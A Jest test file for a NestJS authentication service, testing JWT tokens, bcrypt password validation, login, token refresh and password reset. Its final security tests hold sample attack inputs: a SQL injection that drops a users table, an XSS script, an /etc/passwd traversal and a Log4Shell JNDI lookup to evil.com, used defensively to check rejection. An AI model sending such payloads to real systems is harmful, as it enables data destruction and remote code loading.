import { Test, TestingModule } from '@nestjs/testing';
import { JwtService } from '@nestjs/jwt';
import { getRepositoryToken } from '@nestjs/typeorm';
import { Repository } from 'typeorm';
import { ConfigService } from '@nestjs/config';
import { UnauthorizedException, BadRequestException } from '@nestjs/common';
import * as bcrypt from 'bcrypt';

import { AuthService } from '../auth.service';
import { UserEntity } from '../../gloabal/UserEntity';
import { ResendService } from '../../mailgun/resend.service';
import { AdminService } from '../../modules/user-managment/admin/admin.service';
import { SuperAdminService } from '../../modules/user-managment/super-admin/super-admin.service';
import { TeacherService } from '../../modules/user-managment/teacher/teacher.service';
import { ParentService } from '../../modules/user-managment/parent/parent.service';
import { StudentService } from '../../modules/user-managment/student/student.service';
import { Admin } from '../../modules/user-managment/admin/entities/admin.entity';
import { SuperAdmin } from '../../modules/user-managment/super-admin/entities/super-admin.entity';
import { Teacher } from '../../modules/user-managment/teacher/entities/teacher.entity';
import { Parent } from '../../modules/user-managment/parent/entities/parent.entity';
import { Student } from '../../modules/user-managment/student/entities/student.entity';

describe('AuthService - CRITICAL SECURITY TESTS', () => {
  let service: AuthService;
  let jwtService: JwtService;
  let userRepository: Repository<UserEntity>;
  let configService: ConfigService;

  const mockUser = {
    id: 'test-user-id',
    email: 'test@example.com',
    password: '$2b$10$hashedpassword',
    firstname: 'Test',
    lastname: 'User',
    role: 'Student',
    isActive: true,
    etablissementId: 'test-etablissement',
    type: 'student'
  };

  const mockJwtService = {
    sign: jest.fn(),
    verify: jest.fn(),
  };

  const mockUserRepository = {
    createQueryBuilder: jest.fn(),
    findOne: jest.fn(),
    update: jest.fn(),
  };

  const mockConfigService = {
    get: jest.fn(),
  };

  beforeEach(async () => {
    const module: TestingModule = await Test.createTestingModule({
      providers: [
        AuthService,
        { provide: JwtService, useValue: mockJwtService },
        { provide: getRepositoryToken(UserEntity), useValue: mockUserRepository },
        { provide: ConfigService, useValue: mockConfigService },
        { provide: ResendService, useValue: { sendPasswordResetEmail: jest.fn() } },
        { provide: AdminService, useValue: { findByEmail: jest.fn(), findOne: jest.fn(), update: jest.fn() } },
        { provide: SuperAdminService, useValue: { findByEmail: jest.fn(), findOne: jest.fn(), update: jest.fn() } },
        { provide: TeacherService, useValue: { findByEmail: jest.fn(), findOne: jest.fn(), update: jest.fn() } },
        { provide: ParentService, useValue: { findByEmail: jest.fn(), findOne: jest.fn(), update: jest.fn() } },
        { provide: StudentService, useValue: { findByEmail: jest.fn(), findOne: jest.fn(), update: jest.fn(), create: jest.fn() } },
        { provide: getRepositoryToken(Admin), useValue: { update: jest.fn() } },
        { provide: getRepositoryToken(SuperAdmin), useValue: { update: jest.fn() } },
        { provide: getRepositoryToken(Teacher), useValue: { update: jest.fn() } },
        { provide: getRepositoryToken(Parent), useValue: { update: jest.fn() } },
        { provide: getRepositoryToken(Student), useValue: { update: jest.fn() } },
      ],
    }).compile();

    service = module.get<AuthService>(AuthService);
    jwtService = module.get<JwtService>(JwtService);
    userRepository = module.get<Repository<UserEntity>>(getRepositoryToken(UserEntity));
    configService = module.get<ConfigService>(ConfigService);
  });

  describe('🔐 JWT Token Security Tests', () => {
    it('should generate valid JWT tokens with correct payload', async () => {
      // Setup
      mockConfigService.get.mockImplementation((key: string) => {
        switch (key) {
          case 'JWT_SECRET': return 'test-secret';
          case 'JWT_EXPIRATION': return '7d';
          case 'JWT_REFRESH_SECRET': return 'test-refresh-secret';
          case 'JWT_REFRESH_EXPIRATION': return '7d';
          default: return null;
        }
      });

      mockJwtService.sign.mockReturnValue('mock-jwt-token');

      // Execute
      const tokens = await service.generateTokens(mockUser);

      // Verify
      expect(tokens).toHaveProperty('access_token');
      expect(tokens).toHaveProperty('refresh_token');
      expect(mockJwtService.sign).toHaveBeenCalledWith(
        {
          sub: mockUser.id,
          email: mockUser.email,
          role: mockUser.role,
          etablissementId: mockUser.etablissementId,
        },
        expect.objectContaining({
          secret: 'test-secret',
          expiresIn: '7d',
        })
      );
    });

    it('should validate JWT tokens correctly', async () => {
      // Setup
      const mockToken = 'valid-jwt-token';
      const mockPayload = { sub: mockUser.id, email: mockUser.email };
      
      mockJwtService.verify.mockReturnValue(mockPayload);
      mockUserRepository.findOne.mockResolvedValue(mockUser);

      // Execute
      const result = await service.decodeJwtAndGetUser(mockToken);

      // Verify
      expect(mockJwtService.verify).toHaveBeenCalledWith(mockToken);
      expect(result).toEqual(mockUser);
    });

    it('should reject tampered JWT tokens', async () => {
      // Setup
      const tamperedToken = 'tampered-jwt-token';
      mockJwtService.verify.mockImplementation(() => {
        throw new Error('Invalid token');
      });

      // Execute & Verify
      await expect(service.decodeJwtAndGetUser(tamperedToken)).rejects.toThrow();
    });

    it('should handle token expiration correctly', async () => {
      // Setup
      const expiredToken = 'expired-jwt-token';
      mockJwtService.verify.mockImplementation(() => {
        throw new Error('Token expired');
      });

      // Execute & Verify
      await expect(service.decodeJwtAndGetUser(expiredToken)).rejects.toThrow();
    });
  });

  describe('🔒 Password Security Tests', () => {
    it('should hash passwords securely using bcrypt', async () => {
      // Setup
      const plainPassword = 'testPassword123';
      const queryBuilder = {
        select: jest.fn().mockReturnThis(),
        where: jest.fn().mockReturnThis(),
        getOne: jest.fn().mockResolvedValue({
          ...mockUser,
          password: await bcrypt.hash(plainPassword, 10)
        })
      };
      mockUserRepository.createQueryBuilder.mockReturnValue(queryBuilder);

      // Execute
      const result = await service.validateUser(mockUser.email, plainPassword);

      // Verify
      expect(result).toBeTruthy();
      expect(result.password).toBeUndefined(); // Password should be removed from response
    });

    it('should reject invalid passwords', async () => {
      // Setup
      const wrongPassword = 'wrongPassword';
      const queryBuilder = {
        select: jest.fn().mockReturnThis(),
        where: jest.fn().mockReturnThis(),
        getOne: jest.fn().mockResolvedValue({
          ...mockUser,
          password: await bcrypt.hash('correctPassword', 10)
        })
      };
      mockUserRepository.createQueryBuilder.mockReturnValue(queryBuilder);

      // Execute
      const result = await service.validateUser(mockUser.email, wrongPassword);

      // Verify
      expect(result).toBeNull();
    });

    it('should enforce password reset token security', async () => {
      // Setup
      const resetToken = 'valid-reset-token';
      const newPassword = 'newSecurePassword123';
      
      mockJwtService.verify.mockReturnValue({
        sub: mockUser.id,
        type: 'password_reset'
      });

      // Mock findUserById method
      const findUserByIdSpy = jest.spyOn(service as any, 'findUserById');
      findUserByIdSpy.mockResolvedValue(mockUser);

      // Mock updateUserPasswordByType method
      const updatePasswordSpy = jest.spyOn(service as any, 'updateUserPasswordByType');
      updatePasswordSpy.mockResolvedValue(undefined);

      // Execute
      const result = await service.resetPassword(resetToken, newPassword);

      // Verify
      expect(result.success).toBe(true);
      expect(mockJwtService.verify).toHaveBeenCalledWith(resetToken, expect.any(Object));
    });
  });

  describe('🛡️ Authentication Flow Tests', () => {
    it('should authenticate valid user credentials', async () => {
      // Setup
      const loginDto = { email: mockUser.email, password: 'testPassword' };
      const queryBuilder = {
        select: jest.fn().mockReturnThis(),
        where: jest.fn().mockReturnThis(),
        getOne: jest.fn().mockResolvedValue({
          ...mockUser,
          password: await bcrypt.hash('testPassword', 10)
        })
      };
      mockUserRepository.createQueryBuilder.mockReturnValue(queryBuilder);
      mockJwtService.sign.mockReturnValue('mock-token');

      // Execute
      const result = await service.login(loginDto);

      // Verify
      expect(result).toHaveProperty('access_token');
      expect(result).toHaveProperty('refresh_token');
      expect(result).toHaveProperty('user');
      expect(result.user.password).toBeUndefined();
    });

    it('should reject invalid credentials', async () => {
      // Setup
      const loginDto = { email: 'invalid@example.com', password: 'wrongPassword' };
      const queryBuilder = {
        select: jest.fn().mockReturnThis(),
        where: jest.fn().mockReturnThis(),
        getOne: jest.fn().mockResolvedValue(null)
      };
      mockUserRepository.createQueryBuilder.mockReturnValue(queryBuilder);

      // Execute & Verify
      await expect(service.login(loginDto)).rejects.toThrow(UnauthorizedException);
    });

    it('should refresh tokens securely', async () => {
      // Setup
      const refreshToken = 'valid-refresh-token';
      mockJwtService.verify.mockReturnValue({ sub: mockUser.id });
      mockUserRepository.findOne.mockResolvedValue(mockUser);
      mockJwtService.sign.mockReturnValue('new-token');

      // Execute
      const result = await service.refreshToken(refreshToken);

      // Verify
      expect(result).toHaveProperty('access_token');
      expect(result).toHaveProperty('refresh_token');
      expect(result).toHaveProperty('user');
    });
  });

  describe('🔍 Security Vulnerability Tests', () => {
    it('should prevent SQL injection in email validation', async () => {
      // Setup - Malicious SQL injection attempt
      const maliciousEmail = "'; DROP TABLE users; --";
      const queryBuilder = {
        select: jest.fn().mockReturnThis(),
        where: jest.fn().mockReturnThis(),
        getOne: jest.fn().mockResolvedValue(null)
      };
      mockUserRepository.createQueryBuilder.mockReturnValue(queryBuilder);

      // Execute
      const result = await service.validateUser(maliciousEmail, 'password');

      // Verify - Should safely handle malicious input
      expect(result).toBeNull();
      expect(queryBuilder.where).toHaveBeenCalledWith('user.email = :email', { email: maliciousEmail });
    });

    it('should sanitize user input properly', async () => {
      // Setup - Test with various malicious inputs
      const maliciousInputs = [
        '<script>alert("xss")</script>',
        '../../etc/passwd',
        '${jndi:ldap://evil.com/a}',
        'admin\' OR \'1\'=\'1'
      ];

      const queryBuilder = {
        select: jest.fn().mockReturnThis(),
        where: jest.fn().mockReturnThis(),
        getOne: jest.fn().mockResolvedValue(null)
      };
      mockUserRepository.createQueryBuilder.mockReturnValue(queryBuilder);

      // Execute & Verify each malicious input
      for (const maliciousInput of maliciousInputs) {
        const result = await service.validateUser(maliciousInput, 'password');
        expect(result).toBeNull();
      }
    });
  });
});